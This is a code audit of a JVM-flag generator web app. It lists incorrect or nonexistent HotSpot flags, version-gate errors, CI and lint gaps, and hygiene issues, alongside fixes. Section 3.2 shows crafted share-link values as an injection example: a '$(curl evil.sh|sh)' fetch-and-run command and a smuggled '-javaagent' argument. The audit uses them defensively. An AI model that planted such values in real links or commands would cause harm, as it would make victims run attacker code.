# jvmConfig — Expert Project Analysis

> **Status update (2026-07-04):** All findings in this audit were **fixed on this branch** after it was written — data corrections, legacy-flag support, experimental unlocks, zod-validated share links, CI workflow, dependency prune, hygiene batch, and the §4.7/§8 roadmap items (container-aware sizing via `MaxRAMPercentage`/`InitialRAMPercentage`/`ActiveProcessorCount`, Serial and Epsilon collectors, `ExitOnOutOfMemoryError`, Native Memory Tracking, and vendor-aware collector data with an OpenJDK/Oracle JDK selector that hides Shenandoah on Oracle builds). The findings below describe the state of the code _before_ those fixes and are kept as the audit record; the tests in `src/lib/jvm-data.contract.test.ts` now guard the corrected facts.

**Date:** 2026-07-04
**Scope:** Full review of the codebase on branch `improvements/seo-hardening-and-tests`, from two perspectives: (1) JVM/HotSpot domain correctness of the flags the tool generates, and (2) production-engineering quality of the delivery pipeline.
**Method:** Manual review of `src/lib/jvm.ts`, `src/data/jvm-data.json`, `src/routes/*`, build/deploy config; ran `npm test` (26/26 pass), `npm run lint` (**fails**, 82 errors), `npm audit` (0 vulnerabilities).

---

## Executive Summary

The app is well-built as a piece of frontend engineering: a clean data-driven flag engine extracted from React, a real unit-test suite, security headers, SSR on Netlify, and good SEO plumbing. The dependency tree is currently free of known vulnerabilities.

However, **the product's core value proposition — "we generate correct JVM flags for your JDK version" — has several correctness defects.** Two flags emitted by the tool do not exist in HotSpot at all, and at least three version gates are wrong in ways that produce a command line the JVM will _refuse to start with_ (`Unrecognized VM option` is a fatal startup error, not a warning). Two of these wrong behaviors are enshrined in the test suite, so the tests pass while asserting incorrect JVM facts.

On the delivery side, the biggest gap is **no CI at all** (`.github/workflows` does not exist), and `npm run lint` currently fails — nothing prevents a regression from shipping.

| Severity    | Count | Theme                                                   |
| ----------- | ----- | ------------------------------------------------------- |
| 🔴 Critical | 5     | Generated flags that cause fatal JVM startup failure    |
| 🟠 High     | 5     | Missing gating/unlocks, conflicting collectors, no CI   |
| 🟡 Medium   | 8     | Engine logic dead code, unvalidated URL state, lint red |
| 🔵 Low      | 9     | Hygiene, dated flags, UX nits                           |

---

## 1. 🔴 Critical — Generated flags that break JVM startup

These are the highest-priority issues because a user who copies the output into a launch script gets a JVM that **fails to boot**. HotSpot exits immediately on an unrecognized `-XX` option.

### 1.1 `-XX:+UseSharedArchive` does not exist (`jvm-data.json`, `enableCDS`)

```
"value": "-XX:+UseSharedArchive -XX:SharedArchiveFile=app.jsa"
```

There is no `UseSharedArchive` flag in any HotSpot release. Result on every JDK:

```
Unrecognized VM option 'UseSharedArchive'
Error: Could not create the Java Virtual Machine.
```

**Fix:** the real CDS/AppCDS surface is:

- Use an existing archive: `-XX:SharedArchiveFile=app.jsa -Xshare:on` (or `-Xshare:auto`)
- Create at exit: `-XX:ArchiveClassesAtExit=app.jsa`
- JDK 19+: `-XX:+AutoCreateSharedArchive -XX:SharedArchiveFile=app.jsa`

Also note `minVersion: 10` matches AppCDS (JEP 310, JDK 10), but the corrected flag set should be re-checked per version.

### 1.2 `-XX:ZMaxCompactionPause` does not exist (`zgcMaxCompactionPause`)

There is no such flag in OpenJDK's ZGC — ZGC's tunables are `SoftMaxHeapSize`, `ZCollectionInterval`, `ZAllocationSpikeTolerance`, `ZFragmentationLimit`, `ZUncommit`/`ZUncommitDelay`. ZGC deliberately has no "max pause" knob (pauses are already sub-millisecond by design). This flag appears to be invented and will fail startup on every JDK.

**Fix:** remove it; optionally replace with `-XX:SoftMaxHeapSize=` and `-XX:ZUncommitDelay=`, which are the ZGC options users actually reach for.

### 1.3 `-XX:+ZGenerational` gated at `minVersion: 17` — should be 21

Generational ZGC shipped in **JDK 21** (JEP 439). On JDK 17, `-XX:+ZGenerational` is an unrecognized option → fatal startup failure. The data says `minVersion: 17, maxVersion: 22`, and **`jvm.test.ts` enshrines the bug**:

```ts
// jvm.test.ts — asserts the WRONG behavior as correct:
flags({ JDKVersion: "17 (LTS)", garbageCollector: "zgc", zgcGenerational: true })
  ).toBe("-server -XX:+UseZGC -XX:+ZGenerational");   // fails to boot on real JDK 17
```

**Fix:** `minVersion: 21`. (`maxVersion: 22` is a reasonable choice — in JDK 23 generational became the default and the flag is deprecated; in JDK 24 it's obsolete.) Update the test to match.

### 1.4 CMS `maxVersion: 14` — off by one; CMS was _removed in_ JDK 14

JEP 363 removed CMS **in JDK 14**, so `maxVersion: 14` lets a user select JDK 14 + CMS and get `-XX:+UseConcMarkSweepGC` → `Unrecognized VM option` → fatal. The tests check JDK 8 (works) and JDK 17 (dropped) but skip the actual boundary.

**Fix:** `maxVersion: 13`, plus a boundary test at 13 and 14.

### 1.5 `-XX:+EnableDynamicAgentLoading` gated at `minVersion: 10` — should be 21

This flag was introduced in **JDK 21** by JEP 451 (to opt out of the dynamic-agent-loading warning). It does not exist on JDK 10–20 → fatal startup failure on every LTS a user is likely to pick (11, 17).

**Fix:** `minVersion: 21`, and reword the tooltip — the flag _suppresses the JEP 451 warning_, it doesn't "enable attachment" (attachment already works; it just warns).

---

## 2. 🟠 High — Wrong or missing gating, conflicts, no CI

### 2.1 `-XX:+PrintAssembly` needs `-XX:+UnlockDiagnosticVMOptions`

`PrintAssembly` is a _diagnostic_ flag. Emitted alone the JVM refuses to start:

```
Error: VM option 'PrintAssembly' is diagnostic and must be enabled via -XX:+UnlockDiagnosticVMOptions.
```

It also needs the `hsdis` disassembler library to produce output. **Fix:** emit `-XX:+UnlockDiagnosticVMOptions -XX:+PrintAssembly` and mention hsdis in the tooltip.

### 2.2 ZGC and Shenandoah need `-XX:+UnlockExperimentalVMOptions` on their early JDKs

- ZGC was experimental JDK 11–14 (production in 15, JEP 377). On JDK 11 `-XX:+UseZGC` alone fails: _"Error: VM option 'UseZGC' is experimental and must be enabled via -XX:+UnlockExperimentalVMOptions."_ Also Linux-only until JDK 14.
- Shenandoah was experimental JDK 12–14 (production in 15, JEP 379). Same unlock requirement.
- **Vendor mismatch:** the only vendor offered is "Oracle", but Oracle's JDK builds do not include Shenandoah — it's available in OpenJDK distributions (Temurin, Red Hat, etc.). Selecting Oracle + Shenandoah produces flags that fail on the advertised vendor's JVM at _any_ version.

**Fix:** add a data-driven `requiresUnlock: { experimental: [11,14] }`-style mechanism, and either add real vendors or drop the vendor selector (it currently does nothing — `JVMVendor` never influences `buildFlags`).

### 2.3 Conflicting collector selection is possible (duplicate ZGC/Shenandoah entries)

`useZGC` and `useShenandoahGC` appear as **Performance checkboxes** _and_ as GC-selector choices. A user can select G1 in the GC tab and also tick "Use Z Garbage Collector", producing:

```
-server -XX:+UseG1GC -XX:+UseZGC
```

HotSpot exits with _"Error occurred during initialization of VM: Multiple garbage collectors selected"_. **Fix:** remove both from the performance group; the GC selector is the single source of truth.

### 2.4 `legacyValue` is dead code — JDK 8 users silently get _nothing_

In `buildFlags()` (`src/lib/jvm.ts:151-158`), the version guard returns before the legacy branch can ever run:

```ts
if (c.minVersion && baseVersion < c.minVersion) return; // JDK 8 exits here…
parts.push(
  c.legacyValue && baseVersion < (c.minVersion ?? 9) // …so this condition is never true
    ? c.legacyValue
    : c.value,
);
```

Every `legacyValue` in the data (`-XX:+PrintGCDetails`, `-verbose:gc`, `-verbose:class`, `-verbose:jni`, GC-log rotation, safepoint timing) is unreachable. On JDK 8, checking "Enable GC Logging" emits nothing at all — and the test suite asserts this wrong behavior (`JDK 8 + printGCDetails → "-server"`). The UI also hides these checkboxes for JDK 8, so a JDK 8 user cannot configure GC logging in a tool that claims JDK 8 support.

**Fix:** treat `minVersion` as "version where `value` applies" only when no `legacyValue` exists; when one does, show the option and emit the legacy form below `minVersion`. Add tests for the JDK 8 legacy path. (Note: the legacy GC-rotation value itself is also broken — see 4.2 — fix it while resurrecting it.)

### 2.5 No CI pipeline

There is no `.github/workflows` (and no other CI config). Tests, lint, typecheck, and build are never run automatically, and `npm run lint` is currently failing (see 3.1) — proof the gate is needed. **Fix:** add a GitHub Actions workflow running `npm ci && npm run lint && npx tsc --noEmit && npm test && npm run build` on PRs and pushes to master. Netlify deploy previews exist, but they don't gate on tests.

---

## 3. 🟡 Medium — Engine logic, validation, hygiene

### 3.1 `npm run lint` fails: 82 errors, 7 warnings

Almost all are `prettier/prettier` formatting drift in `src/routes/index.tsx` and `sitemap[.]xml.ts`. `npm run format` fixes ~79 of them. A failing lint script on the main branch of a "PRs welcome" repo blocks contributors.

### 3.2 URL-decoded state is merged unvalidated (`decodeState`)

`?c=` is base64 JSON parsed and spread straight into app state (`index.tsx:76-77`). Values are then concatenated verbatim into the output string:

```ts
parts.push(cfg.maxHeapSize + state.maxHeapSize + (state.heapSizeSelect || ""));
```

A crafted share link (`maxHeapSize: "1g\n$(curl evil.sh|sh)"` or `heapSizeSelect: "m -javaagent:/tmp/x.jar"`) puts attacker-controlled text into a command line the victim is invited to **copy into a shell / launch script**. React escaping prevents XSS, but this is a plausible social-engineering vector for a tool whose entire output is meant to be pasted into terminals. `zod` is already a dependency and is unused.

**Fix:** define a zod schema — numeric strings for sizes, enums for units/GC/version, booleans for checkboxes — and drop unknown keys and malformed values in `decodeState`. This also restores the type safety lost by `JvmState = Record<string, any>`.

### 3.3 Wrong-behavior tests

Beyond 1.3 and 2.4, the suite asserts implementation behavior rather than JVM truth. Consider adding a "flag validity contract" test: a table of `(flag, minJDK, maxJDK)` facts (with JEP references in comments) that the data file must satisfy, so data edits by contributors get domain-checked.

### 3.4 Dead PermGen branch

`usePerm = baseVersion <= 7`, but the JDK selector starts at 8 — the PermGen path (`-XX:PermSize=`) is unreachable from the UI (only tests exercise it). Either add JDK 7 or delete the branch, its data, and the `permSizeSelect` state key.

### 3.5 Duplicate token emission

`printGCApplicationConcurrentTime` and `printGCApplicationStoppedTime` both map to `-Xlog:safepoint`; checking both emits it twice. `buildFlags` should de-duplicate `parts` (or the two checkboxes should be merged into one "Safepoint/pause timing" option on JDK 9+).

### 3.6 Deprecated `escape`/`unescape` in encode/decode (`jvm.ts:93,100`)

Both are deprecated Annex B functions. Replace with `TextEncoder`/`TextDecoder` + `btoa`/`atob` (or `Uint8Array.toBase64()` where available).

### 3.7 No cross-flag semantic validation

Examples the engine happily emits:

- `-Xms` larger than `-Xmx` (JVM exits: _"Initial heap size set to a larger value than the maximum heap size"_).
- `-XX:+UseStringDeduplication` with Parallel GC on JDK < 18 (dedup was G1-only until JDK 18) — ignored with a warning.
- Non-numeric text in size/percent fields goes into the flag string verbatim.

Even light validation (numeric fields, Xms ≤ Xmx warning badge) would materially raise output trustworthiness.

### 3.8 Dual lockfiles

Both `bun.lock` and `package-lock.json` are committed; Netlify builds with npm. Two lockfiles _will_ drift and produce "works locally, differs in prod" dependency trees. Pick one (npm, since prod uses it) and delete the other, or document bun as unsupported.

---

## 4. 🔵 JVM data accuracy — lower-severity domain notes

### 4.1 `-server` prefix is a fossil

The client VM was dropped for 64-bit long ago and `-server` is ignored on JDK 9+ (the launcher accepts it for compatibility). Prefixing every output with it (and counting it in "args") teaches users a 2005-era idiom. Recommend dropping it, or making it an opt-in "legacy" toggle for 32-bit JDK 8.

### 4.2 Legacy GC-rotation value is malformed (currently dead code, see 2.4)

```
"-Xloggc:gc.log.'date +%Y%m%d%H%M%S' -XX:+UseGCLogFileRotation"
```

- Straight single quotes are **not** shell command substitution — the literal string `'date +%Y%m%d%H%M%S'` becomes part of the filename (backticks or `$(date …)` were intended, and either is shell-specific anyway).
- `-XX:+UseGCLogFileRotation` without `-XX:NumberOfGCLogFiles` and `-XX:GCLogFileSize` doesn't rotate. If this option is resurrected per 2.4, use `%t` in the filename and include both sizing flags.

### 4.3 `-XX:+CompactStrings` is default-on since JDK 9

Emitting it is a no-op; the only meaningful use is `-XX:-CompactStrings` to _disable_. Listing it under "Performance — Enable" implies users gain something by checking it. Remove or reframe.

### 4.4 `-XX:hashCode=` is obscure and unlock-sensitive

The `hashCode` algorithm selector is an unstable HotSpot tuning knob (marked "(Unstable)" in `globals.hpp`); on modern JDKs it requires `-XX:+UnlockExperimentalVMOptions`, and it interacts poorly with the JDK 25 compact-object-headers work. It's an odd inclusion for a general-audience tool — verify current behavior per JDK or drop the whole "Additional" tab.

### 4.5 `-XX:+AggressiveOpts` was a no-op before removal

`maxVersion: 10` is safe (deprecated 11, obsolete 12), but by JDK 8 the flag toggled almost nothing. Consider removing rather than curating a placebo.

### 4.6 Placeholder paths emitted as-is

`-XX:HeapDumpPath=/tmp/heapDump.hprof` and `-XX:ErrorFile=/path/to/error_file.log` ship literal placeholder paths in a "copy-ready" string (and are POSIX-only). Make these paths editable inputs, and prefer `%p`/`%t` patterns (`-XX:ErrorFile=hs_err_%p.log`).

### 4.7 Missing modern, high-value options

For a tool aimed at production tuning, notable absences: `-XX:MaxRAMPercentage`/`InitialRAMPercentage` (the correct heap sizing approach in containers — arguably more important today than `-Xmx`), `-XX:+ExitOnOutOfMemoryError`, `-XX:ActiveProcessorCount`, `-XX:NativeMemoryTracking`, Serial GC and Epsilon GC in the collector list, and `-XX:SoftMaxHeapSize` for ZGC.

### 4.8 Minor labeling

"Default (G1 for JDK 9+)" is correct but could note the JDK 8 default is Parallel. `stringDeduplication`'s `minVersion: 8` is really 8u20+ _with G1_.

---

## 5. Security posture — mostly good

**Good:** strict security headers in `netlify.toml` (HSTS w/ preload, `frame-ancestors 'none'`, nosniff, sensible Permissions-Policy); CSP with `object-src 'none'`, `base-uri 'self'`; no secrets in repo; `npm audit` clean, with `overrides` proactively patching transitive `esbuild` and `@opentelemetry/core`.

**Findings:**

- `script-src 'self' 'unsafe-inline'` — needed today for the inline theme script and JSON-LD. Both are static, so CSP hashes (`'sha256-…'`) could replace `'unsafe-inline'` cheaply.
- The share-link injection vector (3.2) is the main app-level risk.
- Google Fonts (`fonts.googleapis.com`/`gstatic`) is the only third-party runtime dependency; self-hosting Inter/JetBrains Mono would allow tightening CSP further, remove a GDPR-adjacent IP leak, and speed up first paint.

---

## 6. Production readiness & delivery

| Area                  | Status                | Notes                                                                                                                                                                            |
| --------------------- | --------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| CI                    | ❌ Missing            | No workflows; lint currently red (2.5, 3.1)                                                                                                                                      |
| Tests                 | ⚠️ Present but flawed | 26 pass fast; two enshrine wrong JVM facts; no boundary/UI tests; no coverage reporting                                                                                          |
| Build reproducibility | ⚠️                    | `netlify.toml` uses `npm install` — should be `npm ci`; dual lockfiles (3.8)                                                                                                     |
| Runtime pinning       | ✅                    | `NODE_VERSION=22` pinned; matches README prerequisite                                                                                                                            |
| Headers/SEO           | ✅                    | robots.txt + dynamic sitemap + canonical + JSON-LD all correct and consistent on `jvmconfig.in`                                                                                  |
| Monitoring            | ❌                    | `reportLovableError` calls `window.__lovableEvents`, which won't exist outside the Lovable editor — production errors go nowhere. No analytics/RUM either (fine if intentional). |
| Repo hygiene          | ⚠️                    | See below                                                                                                                                                                        |

**Repo hygiene details:**

- `package.json` is still named `tanstack_start_ts` (template leftover) and has no `version` field.
- `CNAME` (`jvmconfig.in`) at repo root is a GitHub Pages relic; Netlify ignores it — delete to avoid confusion.
- Untracked `.lovable/` directory sitting in the working tree; `.lovable` is not in `.gitignore` (only `.tanstack`, `.netlify` etc. are).
- Lovable scaffolding still shipped: `lovable-error-reporting.ts`, `error-capture.ts`, `error-page.ts`, `@lovable.dev/vite-tanstack-config` — decide to own or remove.
- `nitro: "3.0.260603-beta"` — a hard-pinned beta build in devDependencies; revisit once stable.
- Heavy unused dependency surface: `recharts`, `embla-carousel-react`, `react-hook-form` + `@hookform/resolvers`, `date-fns`, `input-otp`, `react-day-picker`, `react-resizable-panels`, `vaul`, `cmdk`, and ~40 shadcn `ui/` components for an app that uses ~7 of them. Tree-shaking limits bundle impact, but it inflates install time, audit surface, and Dependabot noise. Prune.
- Missing OSS files for a "PRs welcome" repo: `CONTRIBUTING.md`, issue/PR templates, `SECURITY.md`.

**Minor UX:** the copy shortcut `⌘/Ctrl+Shift+C` collides with Chrome/Edge DevTools' inspect-element shortcut, which the page cannot always preempt. Consider `⌘/Ctrl+Shift+K` or a plain button-focused flow.

---

## 7. What's genuinely good (keep doing this)

- **`src/lib/jvm.ts` extraction** — pure, React-free, unit-testable engine with the JSON file as single source of truth. This is exactly the right architecture, and it's why every fix above is a small data or engine patch.
- Real tests with meaningful cases (falsy-but-valid `hashCode=0`, encode/decode round-trips, malformed-input handling).
- Thoughtful frontend details: SSR-safe state init, debounced URL sync, `aria-live` copy announcements, no-flash theme script, sticky output panel.
- Security headers and SEO done properly on a hobby-scale project — rarer than it should be.

---

## 8. Prioritized action plan

1. **Fix the five Critical data bugs** (1.1–1.5) — pure `jvm-data.json` edits + test updates; an afternoon of work that fixes the product's core promise.
2. **Add CI** (lint + typecheck + test + build) and run `npm run format` to get lint green first.
3. **Resurrect `legacyValue`** handling for JDK 8 (2.4) with corrected legacy strings (4.2).
4. **Remove GC checkboxes from the performance group** (2.3) and add the experimental/diagnostic unlock mechanism (2.1, 2.2).
5. **Zod-validate `decodeState`** (3.2) — closes the share-link injection vector and restores typing.
6. Add a flag-validity contract test (3.3) so future data contributions are domain-checked.
7. Hygiene batch: drop `-server` default, single lockfile, `npm ci` on Netlify, prune unused deps, rename package, delete `CNAME`, decide on Lovable scaffolding.
8. Roadmap: container-era flags (`MaxRAMPercentage`), Serial/Epsilon GC, vendor-aware data or vendor removal.

---

_Generated by an expert JVM + production-systems review, 2026-07-04. JEP references: 158 (unified logging), 189/379 (Shenandoah), 310 (AppCDS), 363 (CMS removal), 377 (ZGC production), 439/474/490 (generational ZGC), 450/519 (compact object headers), 451 (dynamic agent loading)._
